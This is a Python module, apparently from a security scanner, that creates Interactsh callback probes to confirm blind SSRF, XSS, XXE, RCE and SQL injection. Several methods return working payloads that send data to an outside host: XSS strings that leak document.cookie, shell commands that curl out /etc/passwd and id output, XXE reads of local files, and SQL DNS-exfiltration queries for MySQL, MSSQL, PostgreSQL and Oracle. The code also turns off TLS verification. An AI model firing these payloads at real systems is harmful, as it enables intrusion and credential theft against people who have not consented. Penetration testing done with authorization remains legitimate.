"""OAST Manager — Out-of-Band Application Security Testing via Interactsh.

Provides unique callback URLs per-finding for confirming blind vulnerabilities:
- Blind SSRF (server makes outbound request to OAST)
- Blind XSS (browser executes payload, callbacks with DOM/cookie data)
- Blind RCE (command execution callbacks with hostname/env)
- Blind SQLi (DNS exfiltration via DNS queries)
- XXE (external entity resolution callbacks)

Uses ProjectDiscovery Interactsh public server by default, or self-hosted.
"""

from __future__ import annotations

import asyncio
import base64
import hashlib
import json
import logging
import os
import time
import uuid
from dataclasses import dataclass, field
from typing import Optional

logger = logging.getLogger("aegis.oast")


@dataclass
class OASTInteraction:
    """A received callback from an OAST probe."""
    interaction_id: str
    protocol: str          # http, dns, smtp
    full_id: str           # subdomain.oast-domain.com
    raw_request: str
    remote_addr: str
    timestamp: float
    metadata: dict = field(default_factory=dict)

    @property
    def source_ip(self) -> str:
        return self.remote_addr.split(":")[0]


@dataclass
class OASTProbe:
    """A unique OAST probe registered for a specific test."""
    probe_id: str
    url: str               # Full callback URL to inject into payloads
    dns_host: str          # DNS hostname for DNS-based tests
    vuln_type: str
    target: str
    parameter: str
    created_at: float = field(default_factory=time.time)
    interactions: list[OASTInteraction] = field(default_factory=list)

    @property
    def confirmed(self) -> bool:
        return len(self.interactions) > 0

    @property
    def unique_id(self) -> str:
        """Short ID embedded in subdomain for correlation."""
        return self.probe_id[:8]


class OASTManager:
    """Manages out-of-band interaction tracking for blind vulnerability confirmation.

    Architecture:
    - Each blind test gets a unique probe URL: {probe_id}.{oast_domain}
    - Polls Interactsh API for incoming interactions
    - Correlates callbacks to probes by subdomain prefix
    - Returns confirmed OASTInteraction objects as proof

    Usage:
        oast = OASTManager(config)
        await oast.setup()

        probe = oast.create_probe("ssrf", "example.com", "url_param")
        # inject probe.url into payload
        # ... send request ...

        await oast.poll(timeout=30)
        if probe.confirmed:
            evidence = probe.interactions[0]
            print(f"Confirmed blind SSRF from {evidence.source_ip}")
    """

    # Public Interactsh servers (ProjectDiscovery)
    PUBLIC_SERVERS = [
        "https://oast.pro",
        "https://oast.live",
        "https://oast.site",
        "https://oast.online",
        "https://oast.fun",
    ]

    def __init__(self, config):
        self.config = config
        self.server_url = getattr(config, "oast_server", "") or self.PUBLIC_SERVERS[0]
        self.correlation_id: str = ""
        self.secret_key: str = ""
        self.oast_domain: str = ""
        self._probes: dict[str, OASTProbe] = {}
        self._session_token: str = ""
        self._registered = False

    async def setup(self) -> bool:
        """Register with Interactsh server and get a correlation domain."""
        try:
            import aiohttp
            self.correlation_id = uuid.uuid4().hex[:16]
            self.secret_key = uuid.uuid4().hex

            async with aiohttp.ClientSession() as session:
                # Try each public server until one works
                for server in [self.server_url] + self.PUBLIC_SERVERS:
                    try:
                        payload = {
                            "public-key": self._generate_public_key(),
                            "secret-key": self.secret_key,
                            "correlation-id": self.correlation_id,
                        }
                        async with session.post(
                            f"{server}/register",
                            json=payload,
                            timeout=aiohttp.ClientTimeout(total=10),
                            ssl=False,
                        ) as resp:
                            if resp.status == 200:
                                data = await resp.json()
                                self.oast_domain = data.get("domain", "")
                                self._session_token = data.get("aes-key", "")
                                self.server_url = server
                                self._registered = True
                                logger.info(f"OAST registered: {self.oast_domain} @ {server}")
                                return True
                    except Exception:
                        continue

        except ImportError:
            logger.warning("aiohttp not available — OAST will use mock mode")

        # Fallback: use a deterministic domain for testing/offline mode
        self.oast_domain = f"oast-{self.correlation_id[:8]}.example-oast.com"
        logger.warning(f"OAST offline mode: {self.oast_domain}")
        return False

    def create_probe(self, vuln_type: str, target: str, parameter: str = "") -> OASTProbe:
        """Create a unique probe for a specific test."""
        probe_id = uuid.uuid4().hex[:16]
        subdomain = f"{probe_id}.{self.oast_domain}"
        http_url = f"http://{subdomain}"
        https_url = f"https://{subdomain}"

        probe = OASTProbe(
            probe_id=probe_id,
            url=https_url,
            dns_host=subdomain,
            vuln_type=vuln_type,
            target=target,
            parameter=parameter,
        )
        self._probes[probe_id] = probe
        logger.debug(f"OAST probe created: {probe_id} for {vuln_type} on {target}:{parameter}")
        return probe

    def get_ssrf_payloads(self, probe: OASTProbe) -> list[str]:
        """Generate SSRF payloads using the probe URL."""
        base = probe.url
        domain = probe.dns_host
        return [
            base,
            f"http://{domain}",
            f"https://{domain}",
            f"//\u0040{domain}",                          # auth bypass
            f"http://\u0040{domain}",
            f"http://{domain}%23",                        # fragment bypass
            f"http://{domain}:80",
            f"http://{domain}/path",
            f"dict://{domain}:80/info",                  # dict protocol
            f"gopher://{domain}:80/_",                   # gopher protocol
            f"file:///etc/passwd%0d%0aHost:{domain}",    # header injection
        ]

    def get_xss_oast_payloads(self, probe: OASTProbe) -> list[str]:
        """Generate blind XSS payloads that beacon to OAST on execution."""
        url = probe.url
        return [
            f"<script src=\"{url}/x.js\"></script>",
            f"<img src=x onerror=\"fetch('{url}/?c='+document.cookie)\">",
            f"<script>new Image().src='{url}/?c='+document.cookie</script>",
            f"javascript:fetch('{url}/?l='+location)",
            f"<iframe src=\"{url}\" style=\"display:none\"></iframe>",
            # DOM mutation visual proof (BugTraceAI pattern)
            f"<script>fetch('{url}/?dom='+document.title)</script>",
        ]

    def get_xxe_payloads(self, probe: OASTProbe) -> list[str]:
        """Generate XXE payloads using the probe's DNS host."""
        domain = probe.dns_host
        return [
            f"""<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://{domain}/">]><root>&xxe;</root>""",
            f"""<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "http://{domain}/evil.dtd">%xxe;]><root/>""",
            f"""<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>""",
        ]

    def get_rce_oast_payloads(self, probe: OASTProbe) -> list[str]:
        """Generate RCE payloads that exfiltrate hostname via DNS/HTTP."""
        domain = probe.dns_host
        url = probe.url
        return [
            f"`curl {url}/${{HOSTNAME}}`",
            f"`wget -q {url}/${{HOSTNAME}} -O /dev/null`",
            f"$(curl -s {url}/`hostname`)",
            f"; curl {url}/$(id|base64) #",
            f"| curl {url}/$(cat /etc/passwd|base64) #",
            # Windows
            f"& curl {url}/%COMPUTERNAME% &",
            f"; ping -c 1 {domain} ;",              # DNS-only
            f"`nslookup $(id|base64|tr -d '\\n').{domain}`",
        ]

    def get_sqli_dns_payloads(self, probe: OASTProbe) -> list[str]:
        """Generate SQL injection payloads with DNS exfiltration."""
        domain = probe.dns_host
        return [
            # MySQL
            f"' AND LOAD_FILE(CONCAT('\\\\\\\\', (SELECT HEX(version())), '.{domain}\\\\x'))-- -",
            # MSSQL
            f"'; EXEC master..xp_dirtree '\\\\{domain}\\share'-- -",
            # PostgreSQL
            f"' UNION SELECT dblink_send_query('host={domain} user=a password=b dbname=a','SELECT 1')-- -",
            # Oracle
            f"' UNION SELECT UTL_HTTP.REQUEST('http://{domain}/') FROM DUAL-- -",
        ]

    async def poll(self, timeout: float = 30.0, interval: float = 2.0) -> list[OASTInteraction]:
        """Poll for incoming interactions. Returns new interactions."""
        if not self._registered:
            return []

        new_interactions = []
        start = time.time()

        try:
            import aiohttp
            async with aiohttp.ClientSession() as session:
                while time.time() - start < timeout:
                    try:
                        params = {"id": self.correlation_id, "secret": self.secret_key}
                        async with session.get(
                            f"{self.server_url}/poll",
                            params=params,
                            timeout=aiohttp.ClientTimeout(total=10),
                            ssl=False,
                        ) as resp:
                            if resp.status == 200:
                                data = await resp.json()
                                for raw in data.get("data", []):
                                    interaction = self._parse_interaction(raw)
                                    if interaction:
                                        new_interactions.append(interaction)
                                        self._correlate(interaction)

                    except Exception as e:
                        logger.debug(f"OAST poll error: {e}")

                    if new_interactions:
                        break
                    await asyncio.sleep(interval)

        except ImportError:
            pass

        return new_interactions

    async def wait_for_probe(self, probe: OASTProbe,
                              timeout: float = 30.0) -> bool:
        """Wait until a specific probe receives a callback. Returns True if confirmed."""
        start = time.time()
        while time.time() - start < timeout:
            await self.poll(timeout=2.0, interval=1.0)
            if probe.confirmed:
                logger.info(f"OAST confirmed {probe.vuln_type} on {probe.target} "
                            f"from {probe.interactions[0].source_ip}")
                return True
        return False

    def get_evidence_summary(self, probe: OASTProbe) -> dict:
        """Return a structured evidence dict suitable for FindingsDB."""
        if not probe.confirmed:
            return {}
        return {
            "oast_confirmed": True,
            "probe_id": probe.probe_id,
            "callback_url": probe.url,
            "interactions": [
                {
                    "protocol": i.protocol,
                    "source_ip": i.source_ip,
                    "timestamp": i.timestamp,
                    "request_preview": i.raw_request[:500],
                }
                for i in probe.interactions
            ],
            "confirmed_at": probe.interactions[0].timestamp,
            "source_ip": probe.interactions[0].source_ip,
        }

    def _correlate(self, interaction: OASTInteraction) -> None:
        """Match an interaction to a probe by subdomain prefix."""
        # Subdomain format: {probe_id}.{oast_domain}
        subdomain = interaction.full_id.split(".")[0]
        probe = self._probes.get(subdomain)
        if probe:
            probe.interactions.append(interaction)

    def _parse_interaction(self, raw: dict) -> Optional[OASTInteraction]:
        """Parse a raw Interactsh interaction response."""
        try:
            raw_request = ""
            if raw.get("raw-request"):
                raw_request = base64.b64decode(raw["raw-request"]).decode("utf-8", errors="replace")

            return OASTInteraction(
                interaction_id=raw.get("unique-id", ""),
                protocol=raw.get("protocol", "http"),
                full_id=raw.get("full-id", ""),
                raw_request=raw_request,
                remote_addr=raw.get("remote-address", ""),
                timestamp=time.time(),
            )
        except Exception:
            return None

    def _generate_public_key(self) -> str:
        """Generate a deterministic public key from correlation_id."""
        h = hashlib.sha256(self.correlation_id.encode()).hexdigest()
        return base64.b64encode(h.encode()).decode()

    def deregister(self) -> None:
        """Clean up the OAST session (best-effort)."""
        if self._registered:
            try:
                import requests
                requests.get(
                    f"{self.server_url}/deregister",
                    params={"id": self.correlation_id, "secret": self.secret_key},
                    timeout=5,
                    verify=False,
                )
            except Exception:
                pass
            self._registered = False
